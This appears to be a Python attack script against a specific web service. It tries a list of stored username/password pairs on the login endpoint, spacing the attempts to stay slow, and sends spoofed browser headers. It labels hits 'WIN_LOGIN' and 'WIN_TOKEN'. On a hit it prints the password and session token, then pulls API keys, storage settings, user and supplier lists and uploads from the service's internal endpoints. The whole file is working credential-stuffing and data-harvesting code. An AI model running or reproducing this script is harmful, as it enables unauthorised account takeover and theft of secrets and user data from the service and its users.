import json, time, urllib.request, urllib.error, os

BASE = "https://k.hotkey.top"
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0 Safari/537.36"
START = time.time()

def req(method, path, body=None, headers=None, timeout=15):
    data = json.dumps(body).encode() if body is not None else None
    h = {"User-Agent": UA, "Accept": "application/json"}
    if data is not None:
        h["Content-Type"] = "application/json"
        h["Origin"] = BASE
        h["Referer"] = BASE + "/"
    h.update(headers or {})
    r = urllib.request.Request(BASE + path, data=data, method=method, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, repr(e)

def ip():
    try:
        j = json.loads(urllib.request.urlopen(urllib.request.Request("https://api.ipify.org?format=json", headers={"User-Agent": UA}), timeout=10).read())
        return j.get("ip", "")
    except Exception:
        return "?"

try:
    pairs = json.load(open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "k0102_pairs.json")))
except Exception:
    pairs = []

print("K0102 ORACLE2 START ts=%s pairs=%d" % (time.strftime("%FT%TZ", time.gmtime()), len(pairs)), flush=True)
print("RUNNER_IP", ip(), flush=True)

def dump_with_token(tok):
    eps = ["/api/auth/me", "/api/settings/api-keys", "/api/account/api-keys", "/api/auto-ops/deepseek",
           "/api/settings/oss-storage", "/api/settings/vk-settlement-push", "/api/settings/notifications",
           "/api/users", "/api/suppliers", "/api/uploads", "/api/keys", "/api/auto-ops/overview",
           "/api/stations/model-gaps/supplier", "/api/announcements/latest", "/openapi/v1/key-types"]
    for ep in eps:
        s2, b2 = req("GET", ep, headers={"Authorization": "Bearer " + tok})
        print("@@ %s -> %s" % (ep, s2), b2[:3000].replace("\n", " "), flush=True)
        time.sleep(2)

for i, (u, p) in enumerate(pairs):
    st, b = req("POST", "/api/auth/login", {"username": u, "password": p})
    msg = b[:400].replace("\n", " ")
    print("LOGIN %s/%s -> %s %s (t=%.0f)" % (u, p, st, msg, time.time() - START), flush=True)
    if st == 200:
        print("WIN_LOGIN", u, p, b[:2000], flush=True)
        try:
            j = json.loads(b)
            tok = j.get("token") or j.get("access_token") or (j.get("data") or {}).get("token")
        except Exception:
            tok = None
        if tok:
            print("WIN_TOKEN", tok, flush=True)
            dump_with_token(tok)
        break
    if i != len(pairs) - 1:
        time.sleep(8)
print("DONE_ORACLE2 elapsed=%.0f" % (time.time() - START), flush=True)
